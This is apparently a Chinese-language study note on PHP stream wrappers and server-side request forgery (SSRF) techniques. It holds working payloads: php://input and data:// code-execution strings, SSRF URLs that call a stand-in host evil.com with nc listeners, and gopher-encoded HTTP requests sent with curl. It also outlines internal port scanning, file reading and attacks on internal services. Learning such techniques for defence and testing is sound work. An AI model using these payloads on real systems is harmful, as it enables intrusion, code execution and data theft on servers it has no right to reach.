---
created: 2025-08-13T23:45
updated: 2026-12-05T23:26
---
# 前置知识

## 协议

计算机场景下的协议常常指的是通信协议（⽹络协议）。⽹络协议是通信计算机双⽅必须共同 遵从的⼀组约定。如怎么样建⽴连接、怎么样互相识别等。只有遵守这个约定，计算机之间才 能相互通信交流

## 伪协议

伪协议其实算是⼀个虚概念，就是并不是所有语⾔、所有产品共⽤的。往往是某个语⾔或者某个程序⾃身，为了解决⾃身内部的通信需求，⾃⾏编制的⼀个协议

### PHP

https://www.php.net/manual/zh/wrappers.php

#### file

用于访问本地文件系统，并且不受`allow_url_fopen`，`allow_url_include`影响

```
/path/to/file.ext
relative/path/to/file.ext
fileInCwd.ext
C:/path/to/winfile.ext
C:\path\to\winfile.ext
\\smbserver\share\path\to\winfile.ext
file:///path/to/file.ext
```

#### http/https

访问 HTTP(s) 网址

```
http://example.com
http://example.com/file.php?var1=val1&var2=val2
http://user:password@example.com
https://example.com
https://example.com/file.php?var1=val1&var2=val2
https://user:password@example.com
```

#### ftp/ftps

访问 FTP(s) URLs
FTP使用明文传输数据
FTPS 是在 FTP 基础上增加了SSL/TLS加密层的协议

```
ftp://example.com/pub/file.txt
ftp://user:password@example.com/pub/file.txt
ftps://example.com/pub/file.txt
ftps://user:password@example.com/pub/file.txt
```

#### tftp

TFTP(Trivial File Transfer Protocol,简单文件传输协议)，顾名思义，是一个“简单”的文件传输协议。它比 FTP 简单得多，并且没有安全性可言

```
http://example.com/ssrf.php?url=tftp://evil.com:1337/TESTUDPPACKET 
evil.com:# nc -lvup 1337
Listening on [0.0.0.0] (family 0, port1337)TESTUDPPACKEToctettsize0blksize512timeout3
```

#### sftp

sftp基于SSH(Secure Shell)协议，这是一种与SSH打包在一起的单独协议(不是ftp的升级版)，利用SSH的安全特性来实现文件传输

```
http://example.com/ssrf.php?url=sftp://evil.com:1337/ 
evil.com:$ nc -lvp 1337
Connection from [192.168.0.12] port 1337[tcp/*] 
accepted (family 2, sport 37146)SSH-2.0-libssh2_1.4.2
1234
```

#### php

访问各个输入/输出流(I/O streams)，允许访问 PHP 的输入输出流、标准输入输出和错误描述符， 内存中、磁盘备份的临时文件流以及可以操作其他读取写入文件资源的过滤器，以下是两个常见的

##### php://input

可以访问请求的原始数据的只读流，`将post请求的数据当作php代码执行`
当Content-Type中出现`multipart/form-data`时php://input无效

```
?file=php://input
POST: <?php system('ls');?>
```

##### php://filter

是一种元封装器， 设计用于数据流打开时的`筛选过滤`应用，php://filter 目标使用以下的参数作为它路径的一部分

| 名称                        | 描述                                                         |
| --------------------------- | ------------------------------------------------------------ |
| `resource=<要过滤的数据流>` | 必须参数。它指定了你要筛选过滤的数据流                       |
| `read=<读链的筛选列表>`     | 可选参数。可以设定一个或多个过滤器名称，以管道符（`|`）分隔  |
| `write=<写链的筛选列表>`    | 可选参数。可以设定一个或多个过滤器名称，以管道符（`|`）分隔  |
| `<；两个链的筛选列表>`      | 任何没有以 `read=` 或 `write=` 作前缀的筛选器列表会视情况应用于读或写链 |

```
php://filter/read=convert.base64-encode/resource=index.php
php://filter/resource=index.php
```

过滤器(四类)
https://www.php.net/manual/zh/filters.php

#### zlib/bzip2/zip

压缩流

```
compress.zlib://file.gz
compress.bzip2://file.bz2
zip://archive.zip#dir/file.txt //zip://[压缩包绝对路径]#[压缩包内文件]
```

#### data

数据(RFC 2397)数据流封装器，`用户输入的data://流会被当作php文件执行`

```
data://text/plain;base64,SSBsb3ZlIFBIUAo= // 打印"I love PHP"
data://text/plain,<?php phpinfo()?> //传递明文
```

#### glob

查找匹配的文件路径模式

#### phar

PHP 归档

#### ssh2

 安全外壳协议2

```
ssh2.shell://user:pass@example.com:22/xterm
ssh2.exec://user:pass@example.com:22/usr/local/bin/somecmd
ssh2.tunnel://user:pass@example.com:22/192.168.0.1:14
ssh2.sftp://user:pass@example.com:22/path/to/filename
```

#### rar/ogg/expect

都是默认没有激活的封装协议/封装器

rar:// — RAR

```
rar://<url encoded archive name>[*][#[<url encoded entry name>]]
```

ogg:// — 音频流

```
ogg://soundfile.ogg
ogg:///path/to/soundfile.ogg
ogg://http://www.example.com/path/to/soundstream.ogg
```

expect:// — 处理交互式的流

```
expect://command
```

#### ldap/ldaps/ldapi

ladp代表轻量级目录访问协议。它是IP网络上的一种用于管理和访问分布式目录信息服务的应用程序协议。

```
http://example.com/ssrf.php?url=ldap://localhost:1337/%0astats%0aquit
http://example.com/ssrf.php?url=ldaps://localhost:1337/%0astats%0aquit
http://example.com/ssrf.php?url=ldapi://localhost:1337/%0astats%0aquit
123
```

#### dict

引用允许通过DICT协议使用的定义或单词列表

```
http://example.com/ssrf.php?dict://evil.com:1337/ 
evil.com:$ nc -lvp 1337
Connection from [192.168.0.12] port 1337[tcp/*] 
accepted (family 2, sport 31126)CLIENT libcurl 7.40.0
1234
```

#### gopher

Gopher是一种分布式文档传递服务。利用该服务，用户可以无缝地浏览、搜索和检索驻留在不同位置的信息。

```
gopher://<host>:<port>/<gopher-path>_<TCP数据流>
<port>默认为70
发起多条请求每条要用回车换行去隔开使用%0d%0a隔开，如果多个参数，参数之间的&也需要进行URL编码
```

##### 封装http-GET请求

```
//原始GET请求
GET /testg.php?name=xxx HTTP/1.1
Host: 10.211.55.2
//url编码
%47%45%54%20%2f%74%65%73%74%67%2e%70%68%70%3f%6e%61%6d%65%3d%78%78%78%20%48%54%54%50%2f%31%2e%31%0d%0a%48%6f%73%74%3a%20%31%30%2e%32%31%31%2e%35%35%2e%32
//添加gopher协议头，以%0d%0a结尾(http协议的要求，而不是gopher)
curl gopher://10.211.55.2:80/_%47%45%54%20%2f%74%65%73%74%67%2e%70%68%70%3f%6e%61%6d%65%3d%78%78%78%20%48%54%54%50%2f%31%2e%31%0d%0a%48%6f%73%74%3a%20%31%30%2e%32%31%31%2e%35%35%2e%32%0d%0a
```

##### 封装http-POST请求

```
//原始POST请求
POST /testg.php HTTP/1.1
Host: 10.211.55.2
Content-Type: application/x-www-form-urlencoded
Content-Length: 8

name=xxx
//url编码
%50%4f%53%54%20%2f%74%65%73%74%67%2e%70%68%70%20%48%54%54%50%2f%31%2e%31%0d%0a%48%6f%73%74%3a%20%31%30%2e%32%31%31%2e%35%35%2e%32%0d%0a%43%6f%6e%74%65%6e%74%2d%54%79%70%65%3a%20%61%70%70%6c%69%63%61%74%69%6f%6e%2f%78%2d%77%77%77%2d%66%6f%72%6d%2d%75%72%6c%65%6e%63%6f%64%65%64%0d%0a%43%6f%6e%74%65%6e%74%2d%4c%65%6e%67%74%68%3a%20%38%0d%0a%0d%0a%6e%61%6d%65%3d%78%78%78
//添加gopher协议头，以%0d%0a结尾(http协议的要求，而不是gopher)
curl gopher://10.211.55.2:80/_%50%4f%53%54%20%2f%74%65%73%74%67%2e%70%68%70%20%48%54%54%50%2f%31%2e%31%0d%0a%48%6f%73%74%3a%20%31%30%2e%32%31%31%2e%35%35%2e%32%0d%0a%43%6f%6e%74%65%6e%74%2d%54%79%70%65%3a%20%61%70%70%6c%69%63%61%74%69%6f%6e%2f%78%2d%77%77%77%2d%66%6f%72%6d%2d%75%72%6c%65%6e%63%6f%64%65%64%0d%0a%43%6f%6e%74%65%6e%74%2d%4c%65%6e%67%74%68%3a%20%38%0d%0a%0d%0a%6e%61%6d%65%3d%78%78%78%0d%0a	
```

# 利用方式

利⽤通信协议对内部组件进⾏攻击，ssrf漏洞的存在，帮我们构造了⼀个内部环境的代理agent，通过agent，我们可以对内部环境进⾏窥探，当内部某个组件存在缺陷时就可以攻击

## 一、访问内部web

利用协议：http/https

最初级的ssrf利用，一般内网的web服务没有强鉴权，可能访问到一些开启在127.0.0.1的web应用

## 二、内网端口扫描

利用协议：http/https

与访问内部web类似，利用的实时一种`差分攻击(差别分析攻击)`，简单说就是端口开放与端口不开放情况下得到的返回时间会差别很大，以此来判断端口是否开启

## 三、任意文件读取

利用协议：

```
file //通用
ldap、zlib、phar、tar、rar //php
jar //java
jar war tar
```

通过ssrf对本地文件进行读取，可以用来做代码审计、分析配置文件、密码读取等

## 四、攻击内部应用

特指非web应用

利用协议：dict/gopher

以上的两个协议也被称之为ssrf中的万金油协议，因为其都是封装协议(裸协议)，可以用来封装其他协议进行传输

关于gopher协议的利用
https://www.cnblogs.com/h0cksr/p/16189737.html

## 五、30x跳转

针对`只允许http(s)协议`的情况可以通过`Location: dict://127.0.0.1:6379`跳转到dict协议来绕过限制

> 更多利用方式(HackTricks)
>
> https://book.hacktricks.wiki/zh/pentesting-web/ssrf-server-side-request-forgery/index.html#ssrf-%E6%9C%8D%E5%8A%A1%E5%99%A8%E7%AB%AF%E8%AF%B7%E6%B1%82%E4%BC%AA%E9%80%A0

# Bypass

https://www.secpulse.com/archives/65832.html
https://xz.aliyun.com/t/2115 1
